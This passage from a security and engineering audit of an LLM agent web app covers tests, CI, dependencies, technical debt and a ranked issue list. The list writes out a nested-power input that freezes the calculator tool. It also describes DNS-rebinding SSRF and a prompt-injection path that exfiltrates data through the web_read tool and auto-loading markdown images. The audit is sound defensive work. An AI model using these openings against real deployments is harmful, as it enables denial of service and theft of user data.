| 10.11 | **Committed secrets: none found.** The current tree and full git history were scanned for Google/OpenRouter/OpenAI/Anthropic/Groq/Tavily/GitHub/Neon key shapes and credentialed URLs. Only placeholders and test dummies matched: `.github/workflows/ci.yml:60` (CI Postgres DSN password, dummy), `backend/.env.example:14` (placeholder DSN), `backend/tests/test_config.py:20` and `test_health.py:40` and `test_production_controls.py:16,20,29,54,74` (synthetic test markers). `spike/check_key.py` takes the key from argv and stores none. All `*.env.example` key values are empty. `.gitignore` excludes `.env`, `*.env` and `.env.local`. No `.env` was ever committed. | git grep + `git log -p` scan | IV | — |
| 10.12 | Cookie flags: `HttpOnly`, `Secure` and `SameSite=None` only when the scheme is https (relies on `--proxy-headers`), `Lax` otherwise; max-age 90 days. | `identity_dep.py:55-63`; `test_runs_api.py:188` | IV | — |
| 10.13 | `X-Request-ID` is accepted verbatim, with no length or charset limit, and is echoed and logged. The JSON renderer escapes it, so the risk is low. | `request_id.py:24` | BR (minor) | P3 |
| 10.14 | `POST /providers/test` can be used as a free key-validity oracle for stolen keys, from the server's IP, at 10/min per (bypassable) key. | `providers.py:109-170` | BR (minor) | P3 |

---

## 11. Evaluation

- **Golden set.** `app/eval/golden.json` has **12 goals**. Fields: id, goal, kind, expected_tool, acceptable_tools, min_steps, answer_contains, requires, why. ROADMAP M39 asks for 30+.
- **Metrics.** `metrics.py` computes success rate, first-tool selection accuracy (accepting alternatives, with "unscored" when the run died first), answer accuracy (substring/numeric tolerant), groundedness (fact must appear in an observation, plus a citation `[n]` when retrieval was used), step efficiency against `min_steps`, degraded runs (a tool was unavailable), and total tokens. There is no cost, no tool precision/recall (despite M41), and no LLM judge (M42).
- **Runner.** `runner.py:20-51`, invoked as `python cli.py eval`. It is **live-only** and spends trial/hosted quota (`run_agent(db, goal)` in TRIAL mode, which needs `HOSTED_API_KEY`). There is no replay harness or fixtures (M40 missing), and no injection red-team (M43 missing).
- Scoring logic is unit-tested offline (`test_eval.py`, 27 tests). The "100% baseline" claimed in commit `275bd31` has no committed result artifact to check it against.

---

## 12. Tests

**Backend:** 17 files, 277 `test_` functions before parametrisation. Files that need Postgres through `SessionLocal`: `test_runs_api`, `test_f0_endpoints`, `test_identity_transport`, `test_production_controls`, and `test_health::test_deps_ok_against_the_real_database`. `test_agent_loop` uses in-memory SQLite.

| File | What it really verifies |
|---|---|
| `test_agent_loop.py` (27) | Budget math, observation fencing, selector outcomes (ACT/DONE/RETRY/FAILED, threshold, unknown tool, never raises), full loop against SQLite with a scripted provider: retries capped, repair turn, trace order, on_step. **Gaps:** cancel, wall clock inside the loop, token accounting. |
| `test_anthropic.py` (16) | Body shaping, parsing, error-type classification, headers and usage (mock transport). |
| `test_gemini.py` (16) | Schema translation, role mapping, parsing, 429 permanent vs transient. |
| `test_provider_manager.py` (43) | Catalogue integrity, adapter selection, BYOK never falls back, trial with an *injected* quota_check, URL guard (static IPs, mocked DNS to metadata, loopback), OpenAI-compatible classification. Several catalogue-count tests are data assertions (weak). |
| `test_llm_base.py` (3) | Non-JSON 200 → permanent error. |
| `test_calculator.py` (9) | Arithmetic correctness, grammar rejections, `2**10000000`. **Misses nested-power DoS** (§7.1). |
| `test_tools.py` (15) | Registry rules, executor (unknown, invalid, raising, hanging, wrong type), cache semantics, builtin registry contents. |
| `test_knowledge.py` (15) | P1 mapping, X-API-Key and path, retry and no-retry rules, unavailable vs empty. |
| `test_web_search.py` (13) | Tavily mapping, auth/quota classification, truncation. |
| `test_web_read.py` (16) | Scheme and host checks, mocked-DNS private IP, redirect into private range, extraction, Firecrawl selection and quota. **No rebinding test.** |
| `test_config.py` (9) | Required fields, psycopg2 rejection, provider-key validation, bounds. |
| `test_eval.py` (27) | Scoring logic; `test_golden_set_loads_and_has_twelve_goals` is a count assertion (weak). |
| `test_health.py` (5) | Liveness ignores the DB, deps reports without leaking the DSN, real-DB OK. |
| `test_identity_transport.py` (5) | Token issue/echo, header ownership with no cookie, SSE via `?token=`, header beats cookie. |
| `test_runs_api.py` (30) | Token signing/expiry/tamper, IP hash, rate limit (**cookie path only**), 202 contract, cookie flags, refusal mapping (**trial 429 test is tautological: `resolve` is monkeypatched**), IDOR on read/stream/legacy, SSE behaviours. The background task is neutralised throughout. |
| `test_f0_endpoints.py` (17) | Scoped repository, list/pagination, metrics fields, provider catalogue/test endpoint (SSRF URL, non-tool model), cancel ownership. **The loop honouring cancel is not tested.** |
| `test_production_controls.py` (11) | Redaction patterns and DB write path, reaper with synthetic timestamps. **The deploy-restart scenario is not tested** (§5.1). |

**Frontend**

| File | Verifies |
|---|---|
| `src/lib/sources.test.ts` | Source extraction, numbering, malformed items. |
| `src/lib/utils.test.ts` | Formatting and day grouping (pure utilities). |
| `src/components/run/StatusBadge.test.tsx` | Label and animation classes (low value). |
| `src/hooks/useRunStream.test.ts` | Event ordering and dedup; polling fallback after 3 failures. Does not cover `toStreamStep` correctness (bug §6.5). |
| `e2e/home.spec.ts` | Smoke test of the prod build: heading, input, disabled Run without a provider. All API calls are mocked. |

There are no tests for Home, RunView or Settings logic, cancel UX, or identity refresh.

---

## 13. CI/CD, Docker, deployment, operations

- **CI** (`.github/workflows/ci.yml`). Backend job: ruff, mypy, a written `.env`, `alembic upgrade head` on postgres:16, `pytest -q`, then `pip-audit || true` (non-blocking). Frontend job: `npm ci`, eslint, vitest, `tsc && vite build`, Playwright against `vite preview`, then `npm audit || true`. Docker job: build only, no push and no image scan. Dependabot is configured for pip, npm, docker and actions. **Class: IV.**
- **Docker** (`backend/Dockerfile`): `python:3.12-slim` (no digest pin), non-root uid 1000, `alembic upgrade head && uvicorn --workers 1 --proxy-headers --forwarded-allow-ips='*'`. There is no `HEALTHCHECK`, and migrations run on every boot.
- **Health and readiness**: `/health` is liveness. `/health/deps` always returns 200 and is not usable as a readiness gate. It checks only the DB.
- **Graceful shutdown**: none (§5.3).
- **Observability**: structlog JSON with request_id contextvars is configured (`logging.py`, `request_id.py`), but the app logs almost nothing. The only log lines are reaper/startup in `main.py:43,48,87` and `reaper.py:59`. There is no logging of run start/finish/failure or provider errors, no metrics (Prometheus/OTel), no tracing, and the request_id is not attached to runs or steps. **Class: PI, P1.**
- **Deployment**: the frontend is on Vercel (SPA rewrite), the backend on Render free tier with Neon. The single instance is documented as the scaling boundary.

---

## 14. Dependencies

- **Python 3.12** (`.python-version`, Dockerfile, CI). Pins: fastapi 0.115.0 (starlette <0.39), uvicorn 0.30.6, python-multipart 0.0.32, SQLAlchemy 2.0.35, alembic 1.13.3, psycopg 3.3.4, pydantic 2.9.2, pydantic-settings 2.5.2, httpx 0.27.2, tenacity 9.0.0 (**unused**), selectolax 0.3.21, typer 0.12.5 (**unused**, since the CLI moved to argparse), rich 13.9.2, structlog 24.4.0, slowapi 0.1.9, pytest 9.0.3, ruff 0.16.1, mypy 2.3.0, pip-audit 2.10.1.
  - Starlette <0.39 carries known advisories. The CI comment acknowledges them; for example, the multipart DoS fixed in 0.40, plus later ones. The app has no form or multipart endpoints and no FileResponse, so exploitability is low. Upgrading needs a FastAPI bump. **P2.**
  - FastAPI 0.115.0 and httpx 0.27.2 are about a year or more old.
- **Frontend** (lockfile): react 18.3.1, react-router-dom 6.30.4 (npm audit flags it per the CI comment, with the fix in v7; not independently verified offline), react-markdown 10.1.0, vite 5.4.21 (esbuild 0.21.5 has a dev-server advisory; dev only), vitest 3.2.7, TypeScript 5.9.3. **P2.**
- **Deprecated or legacy items**: `config.py` `ProviderName = Literal["gemini","openrouter"]` and the primary/fallback settings are legacy and force two unused keys. `GeminiProvider` falls back to settings keys.

---

## 15. Technical debt

1. **Dead config** (P2): `max_tokens_per_run`, `max_calls_per_tool`, `trial_*` limits, `trial_tools`, `byok_session_ttl_minutes`, `byok_allow_custom_base_url`, `llm_primary/fallback_provider` (startup-required but otherwise unused), `openrouter_allow_fallbacks`, `gemini_model`/`openrouter_model` (used only by `GeminiProvider` defaults and verify.py).
2. **Schema placeholders** for planning, approvals and cost that are never written (P3).
3. **Docs overclaim** in README Features ("token and per-tool limits", "per-identity, per-IP and global daily limits", "enforces … per-tool call limits") and in the `runs.py`/`step.py` docstrings ("prompt rebuilt from steps", "`WHERE idx > n`") (P1, because operators will trust them).
4. **Unused deps**: tenacity, typer (P3).
5. **Per-run resources never closed**: `httpx.Client` per provider and `ThreadPoolExecutor` per executor (P2).
6. **Tests write to whatever `DATABASE_URL` is in `.env`**. A developer pointing `.env` at Neon prod would write test rows into prod (P2).
7. **`StepView` omits `input`**, which forces a frontend workaround that is wrong (P2).

---

## ROADMAP milestone status (as the code supports it)

| M | Status | M | Status |
|---|---|---|---|
| M1 | Done | M25 | Unverifiable (no committed eval artifact) |
| M2 | Done (tested) | M26 Planner | Missing |
| M3 | Done | M27 | Missing |
| M4 | Done | M28 | Missing |
| M5 | Partial (deps = DB only, no P1 check) | M29 | Missing |
| M6 | Done | M30 | Missing |
| M7 | Done (via openai_compatible) | M31 | Missing |
| M8 | Done | M32 Async acceptance | Done (no <300ms check) |
| M9 | Done (spike/ + PROVIDER_EVALUATION.md) | M33 SSE + replay | Done |
| M10 Prompted-JSON adapter | Partial (repair turn only; no text→tool adapter) | M34 Heartbeat/reaper | Partial (startup-only; misses deploy-killed runs) |
| M11 Router + fallback | Missing | M35 Resume | Missing |
| M12 | Done | M36 Compaction | Missing |
| M13 | Done (per-tool limit missing) | M37 Session memory | Missing (`session_id` stored only) |
| M14 calculator | Done, with DoS gap | M38 Approval gates | Missing |
| M15 | Done | M39 Golden set | Partial (12/30+) |
| M16 | Done | M40 Replay harness | Missing |
| M17 | Done | M41 Metrics | Partial (no cost, precision/recall) |
| M18 | Done (rebinding gap; web_read shipped before M43 gate) | M42 LLM judge | Missing |
| M19 Budget | Partial (steps + seconds; no tokens/cost) | M43 Injection red-team | Missing |
| M20 | Done (fence not escaped) | M44 Docker/Render | Done |
| M21–M24 | Done | M45 Web UI | Done (no approvals) |
| | | M46 Hardening | Partial (rate limit bypassable, quota absent) |
| | | M47/M48 LangGraph | Missing |

---

## Local test commands

```bash
# Backend (Python 3.12 required; 3.14 lacks wheels per requirements.txt)
cd backend
python3.12 -m venv .venv && source .venv/bin/activate   # Windows: .venv\Scripts\activate
pip install -r requirements-dev.txt
# .env must contain (dummy keys are fine; all LLM/tool HTTP is mocked):
#   DATABASE_URL=postgresql+psycopg://postgres:postgres@localhost:5432/campusagent_test   (Postgres, psycopg3 scheme)
#   APP_SECRET=<any>   KNOWLEDGE_BASE_URL=http://localhost:9   KNOWLEDGE_BASE_API_KEY=x
#   GEMINI_API_KEY=x   OPENROUTER_API_KEY=x   (both required by the default primary/fallback validator)
alembic upgrade head
ruff check . && mypy && pytest -q
# Optional live checks (real keys, CampusBrain reachable): python verify.py ; python cli.py eval (needs HOSTED_API_KEY)

# Frontend (CI uses Node 20)
cd frontend && npm ci && npm run lint && npm test && npm run build
npx playwright install chromium && npm run test:e2e
```

Required services: Postgres (16 in CI) for the API, repository, health and redaction tests. No network is needed for the unit tests.

---

## Top 15 issues (ranked)

1. **P0: Hosted-trial quota not implemented.** `quota_check` is never passed, and the per-identity, per-IP and global-daily limits plus `trial_tools` and trial tokens are dead config. Any anonymous API call spends `HOSTED_API_KEY`. `runs.py:183`, `manager.py:214-218`, `config.py:122-132`. Confirmed.
2. **P0: Rate-limit bypass.** `GET /identity` is unlimited, and a fresh cookie means a fresh 10/min bucket, so run creation is unlimited. Header-identity users are keyed by IP (campus NAT). `rate_limit.py:38-42`. Confirmed. The XFF spoof is suspected.
3. **P0: Calculator DoS.** `((((9**99)**99)**99)**99)` passes validation, and GIL-holding big-int math freezes or OOMs the single process. `calculator.py:116-122`. Confirmed by code reading.
4. **P0: DNS-rebinding SSRF in `web_read`.** Validation is resolve-then-connect, and the response text comes back to the attacker through the trace. `web_read.py:64-79,174-176`. Code-confirmed; impact is environment-dependent.
5. **P1: Concurrency exhaustion.** In-process runs each hold a DB connection (pool 20) and a threadpool slot (40). There is no global run cap, and the SSE endpoint is unlimited. `database.py:32-37`, `runs.py:208,367`.
6. **P1: Reaper misses deploy-killed runs.** The 15-minute staleness threshold is applied only at startup, so those runs stay `running` forever. There is no graceful shutdown either. `reaper.py:34`, `main.py:40`.
7. **P1: Expired or rotated identity token orphans every new run** (silent re-mint, the client never refreshes). `identity.ts:31-33`, `identity.py:106-117`.
8. **P1: Custom provider `base_url` SSRF** (rebinding TOCTOU, path/query control, 220-char body echo via `/providers/test`). `BYOK_ALLOW_CUSTOM_BASE_URL` is ignored. `url_guard.py:51-69`, `openai_compatible.py:138`.
9. **P1: Prompt-injection exfiltration.** `web_read` can carry data out, markdown images in the answer auto-load, there is no frontend CSP, the observation fence is unescaped, and there is no M43 red-team. `RunView.tsx:163`, `prompts.py:89-93`.
10. **P1: No per-run token, cost or per-tool cap** (`max_tokens_per_run` and `max_calls_per_tool` unused), and no context compaction. README claims these exist.
11. **P1: Anonymous access to all CampusBrain org documents** through `knowledge_list_documents(status=any)` and `knowledge_read_document(any id)`. Confirm the policy. `knowledge.py:327-405`.
12. **P1: Observability gap.** Run, provider and tool lifecycle are not logged, there are no metrics, and the request_id is not linked to runs. `/health/deps` skips CampusBrain.
13. **P2: Cancel race and untested cancellation.** `_finish(COMPLETED)` can overwrite CANCELLED; there is no CSRF guard on cancel via the cookie; the loop's cancel path is untested. `loop.py:172-213`, `run_repository.py:119`.
14. **P2: SSE and history performance.** Every 0.5s poll loads all steps with full JSON; there is no `runs.identity` index; there is no retention. `runs.py:425`, `run.py:117-122`.
15. **P2: Correctness and UX defects.** `session_id` over 64 chars gives a 500; the polling fallback loses tool arguments (`StepView` has no `input`); RETRY tokens go unrecorded; the partial answer is literal "Calling X with …"; transient retries have no backoff; per-run httpx clients and thread pools are never closed; starlette is pinned by fastapi 0.115.0 with open advisories.
